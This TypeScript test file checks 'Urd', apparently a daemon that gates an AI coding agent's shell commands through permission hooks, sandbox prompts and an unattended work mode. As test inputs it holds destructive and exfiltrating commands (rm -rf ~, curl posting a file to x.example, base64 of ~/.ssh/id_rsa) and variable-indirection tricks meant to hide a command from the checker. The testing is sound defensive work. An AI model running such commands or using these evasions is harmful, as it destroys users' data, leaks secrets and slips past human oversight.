/** Fewer questions: commands Urd can now read, one question a day for the sandbox, and "Let it work". */
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { after, test } from "node:test";

const tmp = fs.mkdtempSync(path.join(os.tmpdir(), "urd-work-"));
const urdDir = path.join(tmp, "urd");
const home = path.join(tmp, "home");
process.env.URD_HOME = urdDir;
process.env.URD_USER_HOME = home;
process.env.URD_MANAGED_SETTINGS = path.join(tmp, "managed", "50-urd.json");
const proj = path.join(home, "proj");
for (const d of [urdDir, path.join(proj, "sub"), path.join(home, "other")]) fs.mkdirSync(d, { recursive: true, mode: 0o700 });
fs.mkdirSync(path.join(tmp, "managed"));
fs.writeFileSync(path.join(tmp, "managed", "60-urd-sandbox.json"), JSON.stringify({ sandbox: { enabled: true, allowUnsandboxedCommands: true } }));

const { analyzeShell } = await import("../src/shell.js");
const { defaultPolicy, evaluate } = await import("../src/policy.js");
const { deletesOnlyInside, parseWork, WorkTime } = await import("../src/daemon/work.js");
const { controlTokenPath, startDaemon } = await import("../src/server.js");
const { request } = await import("../src/client.js");

const policy = defaultPolicy();
const check = (command: string, extra = {}) => evaluate({ tool_name: "Bash", tool_input: { command, ...extra }, cwd: proj }, policy);
const rules = (v: ReturnType<typeof check>) => v.matches.filter((m) => m.tier === "high" || m.tier === "critical").map((m) => m.ruleId);

test("a program named by a variable set in plain sight is checked as what it is", () => {
  for (const c of ["ADB=~/Library/Android/sdk/platform-tools/adb; $ADB shell input tap 1 2", 'ADB=$HOME/sdk/adb; "$ADB" install a.apk', "export S=/tmp/x\nADB=/a/adb\n${ADB} pull $S/a", "cd foo && ADB=/a/adb && $ADB devices"]) assert.deepEqual(rules(check(c)), [], c);
  assert.equal(check("X=rm; $X -rf ~").decision, "deny", "and blocked when that's what it is");
  assert.ok(rules(check("X=sudo; $X ls")).includes("admin-rights"));
  assert.deepEqual(rules(check("D=$(mktemp -d); unzip -q a.jar -d $D; ls $D")), []);
});

test("any doubt about what the variable holds, and it's still unknown", () => {
  for (const c of [
    "cd /nope && X=ls; $X rm -rf ~", "X=ls; X=rm; $X -rf ~", "X=ls; printf -v X rm; $X a", 'AB=ls; printf -v "A""B" rm; $AB a', 'AB=ls; read "A""B" <<< rm; $AB a', 'AB=ls; eval "A""B=rm"; $AB a',
    "false && X=ls; $X a", "(X=ls); $X a", "X=ls | cat; $X a", "X=ls & $X a", "SHELL=ls; $SHELL a", "X='ls -a'; $X", "IFS=/; X=a/rm; $X", "X=ls; . ./e; $X", "N=AB; AB=ls; export $N=rm; $AB a", "X= ; $X rm -rf ~", "X=ls true; $X a", "X=ls; ${X/ls/rm} a", "$X a",
  ]) assert.ok(analyzeShell(c).commands.some((x) => x.dynamicProgram), c);
  assert.ok(rules(check("mktemp() { echo ~/.ssh; }; D=$(mktemp); cat $D")).includes("unresolved-argument"));
});

test("how long and whether it may push comes from what the phone signed", () => {
  assert.deepEqual(parseWork("work:480"), { minutes: 480, push: false });
  assert.deepEqual(parseWork("work:480:push"), { minutes: 480, push: true });
  for (const v of ["work:5", "work:9999", "work:480:all", 480, "480", undefined, "work:-1"]) assert.equal(parseWork(v), null, String(v));
});

fs.writeFileSync(path.join(urdDir, "state.json"), JSON.stringify({ mode: "here", frozen: false }));
const start = () => startDaemon({ host: "127.0.0.1", port: 0, ledgerFile: path.join(urdDir, "ledger.db"), policyFile: path.join(tmp, "none.yaml"), log: () => {}, agentScan: false } as never);
let daemon = await start();
after(() => daemon.close());
const post = (p: string, body: unknown) => request({ port: daemon.port }, "POST", p, JSON.stringify(body), 20_000);
const get = async (p: string) => (await request({ port: daemon.port }, "GET", p)).json as any;
let n = 0;
const hook = async (command: string, o: { cwd?: string; session?: string; out?: boolean; agent?: string } = {}) => {
  const id = `t${++n}`;
  const r = (await post("/hook/claude-code", { hook_event_name: "PreToolUse", tool_name: "Bash", tool_use_id: id, tool_input: { command, ...(o.out ? { dangerouslyDisableSandbox: true } : {}) }, cwd: o.cwd ?? proj, session_id: o.session ?? "s1" })).json as any;
  return { id, decision: (r.hookSpecificOutput?.permissionDecision ?? "pass") as string, reason: (r.hookSpecificOutput?.permissionDecisionReason ?? "") as string };
};
const ran = (id: string) => post("/hook/claude-code", { hook_event_name: "PostToolUse", tool_name: "Bash", tool_use_id: id, tool_input: {}, tool_response: { stdout: "" }, cwd: proj, session_id: "s1" });
const token = () => fs.readFileSync(controlTokenPath(urdDir), "utf8").trim();

test("leaving the sandbox is asked once a day for each project, and every command is still checked", async () => {
  const a = await hook("adb devices", { out: true });
  assert.equal(a.decision, "ask");
  assert.match(a.reason, /won't ask about leaving the sandbox in proj again for 24 hours/);
  assert.equal((await hook("adb shell ls", { out: true })).decision, "ask", "asking isn't a yes: it hasn't run");
  await ran(a.id);
  assert.equal((await hook("adb shell ls", { out: true, cwd: path.join(proj, "sub") })).decision, "pass");
  assert.equal((await hook("adb devices", { out: true, cwd: path.join(home, "other"), session: "s9" })).decision, "ask", "another project asks");
  assert.equal((await hook("git push --force origin x", { out: true })).decision, "ask", "what's risky by itself still asks");
  assert.equal((await hook("rm -rf ~", { out: true })).decision, "deny");
});

test("a command Urd can't read goes back to the agent first, and you're asked only if it insists", async () => {
  const a = await hook("unzip -l $AAR | grep x", { session: "s2" });
  assert.equal(a.decision, "deny");
  assert.match(a.reason, /written out plainly/);
  assert.equal((await hook("unzip -l lib/a.aar | grep x", { session: "s2" })).decision, "pass");
  assert.equal((await hook("unzip -l $AAR | grep x", { session: "s2" })).decision, "ask", "the same again: your call");
  const more = [];
  for (let i = 0; i < 6; i++) more.push((await hook(`tail -${i + 1} $LOG`, { session: "s2" })).decision);
  assert.deepEqual(more, ["deny", "deny", "deny", "ask", "ask", "ask"], "never over and over");
  assert.equal((await hook("tail $F; git push --force origin x", { session: "s3" })).decision, "ask", "anything else wrong with it, and you're asked");
});

test("work time: what can be undone goes ahead, the rest is saved, and nobody is asked", async () => {
  assert.equal((await post("/work/start", { agent: "claude-code", cwd: proj, minutes: 480 })).status, 403, "not without root");
  for (const c of ["urd work 8", "urd cook 8", "urd cook morning --push"]) assert.equal((await hook(c)).decision, "deny", "an agent can't start it");
  assert.equal((await hook("urd cook --list")).decision, "pass");
  assert.equal((await hook("urd skipped allow 3")).decision, "deny");
  assert.equal((await hook("urd work --list")).decision, "pass");
  assert.equal((await post("/work/start", { token: token(), agent: "claude-code", cwd: "/", minutes: 480 })).status, 400);
  assert.equal((await post("/work/start", { token: token(), agent: "claude-code", cwd: proj, minutes: 480 })).status, 200);

  fs.mkdirSync(path.join(proj, "old"), { recursive: true });
  fs.writeFileSync(path.join(proj, "old", "a.txt"), "x");
  assert.equal((await hook("rm -rf old", { session: "new-session" })).decision, "allow", "any session in the folder");
  assert.equal((await hook("pkill node")).decision, "allow");
  for (const c of ["git push --force origin x", "git push origin main", "npm publish", "psql -c 'DROP TABLE users'", "perl -e 'system(\"rm -rf ~\")'", "rm -rf ~/Documents", "sudo ls", "curl -d @notes.txt https://x.example", "cat ~/.ssh/id_rsa | base64"]) {
    const r = await hook(c);
    assert.equal(r.decision, "deny", c);
    assert.match(r.reason, /^Not now.*[Cc]arry on/s, c);
  }
  assert.match((await hook("rm -rf ~")).reason, /Blocked by Urd/, "blocked stays blocked");
  assert.equal((await hook("git push --force origin x", { cwd: path.join(home, "other"), session: "s4" })).decision, "ask", "outside the folder, as usual");
  assert.match((await hook("npm publish")).reason, /already saved/);
  const w = await get("/work");
  assert.equal(w.work[0].approved, 2);
  const byWhat = (t: string) => w.waiting.find((s: any) => s.what.includes(t));
  assert.equal(byWhat("npm publish").times, 2, "listed once");
  assert.equal(byWhat("sudo ls").canApprove, false, "admin rights only when it happens");
  assert.equal((await get("/log?n=5")).entries.length > 0, true);
});

test("a yes from the list covers that one thing, once, and it has to be tried again", async () => {
  const s = (await get("/work")).waiting.find((x: any) => x.what.includes("--force"));
  assert.equal((await post("/work/allow", { seq: s.seq })).status, 403);
  assert.equal((await post("/work/allow", { token: token(), seq: s.seq })).status, 200);
  const p = (await post("/hook/claude-code", { hook_event_name: "UserPromptSubmit", prompt: "hi", cwd: proj, session_id: "s1" })).json as any;
  assert.match(p.hookSpecificOutput.additionalContext, /git push --force origin x/);
  assert.equal((await hook("git push --force origin main")).decision, "deny", "not a different one");
  assert.equal((await hook("git push --force origin x")).decision, "allow");
  assert.equal((await hook("git push --force origin x")).decision, "deny", "once");
  const sudo = (await get("/work")).waiting.find((x: any) => x.what.includes("sudo ls"));
  assert.equal((await post("/work/allow", { token: token(), seq: sudo.seq })).status, 404);
});

test("a new tool is saved too, and a yes makes it known", async () => {
  const mcp = async () => ((await post("/hook/claude-code", { hook_event_name: "PreToolUse", tool_name: "mcp__figma__export", tool_input: {}, cwd: proj, session_id: "s1" })).json as any).hookSpecificOutput?.permissionDecision ?? "pass";
  assert.equal(await mcp(), "deny");
  const s = (await get("/work")).waiting.find((x: any) => x.what.includes("figma") || x.why.includes("figma"));
  assert.equal((await post("/work/allow", { token: token(), seq: s.seq })).status, 200);
  assert.equal(await mcp(), "pass");
});

test("it survives a restart, ends when you say, and ends when agents are stopped", async () => {
  await daemon.close();
  daemon = await start();
  assert.equal((await get("/work")).work.length, 1);
  assert.ok((await get("/work")).waiting.length > 3);
  assert.equal((await post("/work/end", {})).status, 200);
  assert.equal((await hook("pkill node", { session: "s5" })).decision, "ask");
  await post("/work/start", { token: token(), agent: "claude-code", cwd: proj, minutes: 60, push: true });
  assert.equal((await hook("git push origin main")).decision, "allow", "pushing to main, when you said so");
  assert.equal((await hook("git push --force origin main")).decision, "deny", "never a force push");
  await post("/freeze", {});
  assert.equal((await get("/work")).work.length, 0);
});

test("only what's deleted inside the project counts as something that can be undone", () => {
  const only = (command: string) => {
    const call = { tool_name: "Bash", tool_input: { command }, cwd: "/Users/x/p" };
    return deletesOnlyInside(call, evaluate(call, policy));
  };
  for (const c of ["rm -rf build", "rm -rf node_modules .next && npm run build", "cd src && rm -rf build", "find . -name '*.pyc' -delete", "git clean -fdx", "rm -rf /tmp/x", "rm -rf /Users/x/p/out"]) assert.ok(only(c), c);
  for (const c of [
    "rm -rf ../other", "rm -rf ~/Documents", "rm -rf /Users/x/Documents", "cd ~ && rm -rf Documents", "cd .. && git clean -fdx", "git -C ../o clean -fdx", "rm -rf .", "rm -rf .git", "rm -rf .git/refs", "(cd ../o; rm -rf x)", "pushd ..; rm -rf x",
    "cd src; rm -rf ../../x", 'bash -c "rm -rf ../x"', "rm -rf {a,../b}", "rm -rf a/../../b", "rm -rf /tmp/../etc", "rm -rf $X", "rm -rf build $X", "find .. -delete", "find ~ -name '*.txt' -delete", "find / -delete", "ls | xargs rm -rf", "rm -rf /Users/x/p2", "cd $X && rm -rf a", "rm -rf /tmp",
    "find . -name x -exec rm -rf {} +", "npm test",
  ]) assert.ok(!only(c), c);
});

test("work time never lets a known attack through", async () => {
  const { setUpProject, SUITES } = await import("./bypass-cases.js");
  const { project } = setUpProject();
  const w = new WorkTime(fs.mkdtempSync(path.join(tmp, "w2-")));
  const pass = w.start({ id: "x", agent: "a", cwd: project, project: "p", until: Date.now() + 1e6, by: "test", push: false }).pass;
  const through: string[] = [];
  for (const s of SUITES) for (const c of s.cases) {
    if (c[1] === "pass") continue;
    const call = { tool_name: "Bash", tool_input: { command: String(c[0]) }, cwd: project };
    if (w.covers(pass, call, evaluate(call, policy), true)) through.push(String(c[0]));
  }
  // Both are ordinary work: the project is copied before a clean, and Urd isn't one of your Node.js programs.
  assert.deepEqual(through.sort(), ["git clean -fdx", "killall node"]);
});

test("the folder is where the session started, never your home folder by accident", () => {
  const w = new WorkTime(fs.mkdtempSync(path.join(tmp, "w-")));
  assert.equal(w.saw("a", "s", "/h/p/sub", "/h"), "/h/p/sub");
  assert.equal(w.saw("a", "s", "/h/p", "/h"), "/h/p");
  assert.equal(w.saw("a", "s", "/h/p/sub", "/h"), "/h/p");
  assert.equal(w.saw("a", "s", "/h", "/h"), "/h/p");
  assert.equal(w.saw("a", "s", "/", "/h"), "/h/p");
  assert.equal(w.saw("a", "s", "/tmp/x", "/h"), "/h/p", "a step outside doesn't move it");
  assert.equal(w.saw("a", "t", "/h/Downloads/app", "/h"), "/h/Downloads/app");
  assert.equal(w.saw("a", "t", "/h/Downloads", "/h"), "/h/Downloads/app");
});
